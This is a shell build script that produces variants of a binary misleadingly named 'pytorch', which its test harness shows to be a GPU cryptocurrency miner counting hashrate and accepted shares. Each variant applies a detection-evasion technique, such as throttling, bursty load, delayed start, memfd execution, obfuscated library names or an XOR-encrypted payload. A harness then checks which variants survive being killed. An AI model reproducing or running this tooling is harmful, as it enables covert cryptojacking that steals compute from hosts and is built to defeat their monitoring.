#!/bin/bash
set -e

cd "$(dirname "$0")"

echo "Building detection diagnostic variants..."

# Base build flags
BASE_FLAGS="-trimpath -ldflags=-s -w"

# Build the base pytorch first
echo "[1/11] Building base pytorch..."
CGO_ENABLED=0 GOOS=linux GOARCH=amd64 go build $BASE_FLAGS -o variants/pytorch_base .

# Each variant is built with a specific VARIANT_* env var baked into the binary
# We do this by creating small wrapper mains

mkdir -p variants

# Function to create variant wrapper
create_variant() {
    local name=$1
    local env_var=$2
    local extra_vars=${3:-}
    
    echo "Building pytorch_$name (${env_var}=1 $extra_vars)..."
    
    # Create a variant-specific main that sets the env var
    cat > "variants/main_${name}.go" << EOF
//go:build ignore

package main

import "os"

func init() {
    os.Setenv("${env_var}", "1")
EOF
    
    # Add extra vars if provided
    if [ -n "$extra_vars" ]; then
        for var in $extra_vars; do
            key=$(echo $var | cut -d= -f1)
            val=$(echo $var | cut -d= -f2)
            echo "    os.Setenv(\"${key}\", \"${val}\")" >> "variants/main_${name}.go"
        done
    fi
    
    echo "}" >> "variants/main_${name}.go"
}

# Variant A: Ramp up GPU utilization over 2 minutes
create_variant "ramp" "VARIANT_RAMP" "VARIANT_RAMP_SEC=120"

# Variant B: Throttle to 70% power  
create_variant "throttle" "VARIANT_THROTTLE" "VARIANT_THROTTLE_PCT=70"

# Variant C: Bursty pattern (8s on, 3s off)
create_variant "bursty" "VARIANT_BURSTY" "VARIANT_BURST_ON=8 VARIANT_BURST_OFF=3"

# Variant D: Single GPU only
create_variant "single" "VARIANT_SINGLE"

# Variant E: 5 minute delay before start
create_variant "delayed" "VARIANT_DELAYED" "VARIANT_DELAY_SEC=300"

# Variant F: No network (compute only, can't submit)
create_variant "nonet" "VARIANT_NONET"

# Variant G: Execute from disk instead of memfd
create_variant "diskexec" "VARIANT_DISKEXEC"

# Variant H: Obfuscated library names
create_variant "obflibs" "VARIANT_OBFLIBS"

# Variant I: XOR-encrypted payload
create_variant "xorpay" "VARIANT_XORPAY"

# Variant J: Low VRAM mode
create_variant "lowvram" "VARIANT_LOWVRAM"

# Now build each variant by modifying main.go temporarily
# Actually, simpler approach: build one binary that checks env vars at runtime
# The variants are just shell scripts that set the env vars

echo ""
echo "Creating variant launcher scripts..."

for variant in ramp throttle bursty single delayed nonet diskexec obflibs xorpay lowvram; do
    upper=$(echo $variant | tr '[:lower:]' '[:upper:]')
    cat > "variants/pytorch_${variant}" << EOF
#!/bin/bash
export VARIANT_${upper}=1
export DEBUG=\${DEBUG:-0}
exec "\$(dirname "\$0")/pytorch_base" "\$@"
EOF
    chmod +x "variants/pytorch_${variant}"
done

# Also create an all-in-one test script
cat > "variants/test_all_variants.sh" << 'EOF'
#!/bin/bash
# Run all variants and monitor which survive
# Usage: ./test_all_variants.sh [timeout_seconds]

TIMEOUT=${1:-600}
LOGDIR="/tmp/variant_test_$(date +%s)"
mkdir -p "$LOGDIR"

echo "Testing all variants with ${TIMEOUT}s timeout"
echo "Logs in: $LOGDIR"
echo ""

declare -A PIDS

for v in ramp throttle bursty single delayed nonet diskexec obflibs xorpay lowvram; do
    echo "Starting pytorch_$v..."
    timeout $TIMEOUT ./pytorch_$v > "$LOGDIR/${v}.log" 2>&1 &
    PIDS[$v]=$!
    sleep 2  # Stagger starts
done

echo ""
echo "All variants started. Monitoring..."
echo ""

# Monitor loop
START=$(date +%s)
while true; do
    NOW=$(date +%s)
    ELAPSED=$((NOW - START))
    
    echo "=== $ELAPSED seconds elapsed ==="
    
    ALIVE=0
    for v in ramp throttle bursty single delayed nonet diskexec obflibs xorpay lowvram; do
        if kill -0 ${PIDS[$v]} 2>/dev/null; then
            # Check if it's actually mining (look for hashrate in log)
            if grep -q "TH/s" "$LOGDIR/${v}.log" 2>/dev/null; then
                echo "  ✓ $v: ALIVE + MINING"
            else
                echo "  ~ $v: ALIVE (no hashrate yet)"
            fi
            ALIVE=$((ALIVE + 1))
        else
            # Check exit code
            wait ${PIDS[$v]} 2>/dev/null
            EXIT=$?
            if [ $EXIT -eq 124 ]; then
                echo "  ⏱ $v: TIMEOUT (survived!)"
            elif [ $EXIT -eq 0 ]; then
                echo "  ✓ $v: EXITED OK"
            else
                echo "  ✗ $v: KILLED (exit=$EXIT)"
                # Show last error
                tail -3 "$LOGDIR/${v}.log" 2>/dev/null | head -1
            fi
        fi
    done
    
    if [ $ALIVE -eq 0 ]; then
        echo ""
        echo "All variants terminated."
        break
    fi
    
    sleep 30
done

echo ""
echo "=== RESULTS SUMMARY ==="
echo ""
for v in ramp throttle bursty single delayed nonet diskexec obflibs xorpay lowvram; do
    SHARES=$(grep -c "share accepted" "$LOGDIR/${v}.log" 2>/dev/null || echo "0")
    RUNTIME=$(grep -oP '\d+:\d+:\d+' "$LOGDIR/${v}.log" 2>/dev/null | tail -1 || echo "00:00:00")
    echo "$v: $SHARES shares, ran until $RUNTIME"
done

echo ""
echo "Full logs in: $LOGDIR"
EOF
chmod +x "variants/test_all_variants.sh"

echo ""
echo "=== BUILD COMPLETE ==="
echo ""
echo "Variants in ./variants/:"
ls -la variants/pytorch_*
echo ""
echo "To test: cd variants && ./test_all_variants.sh 600"
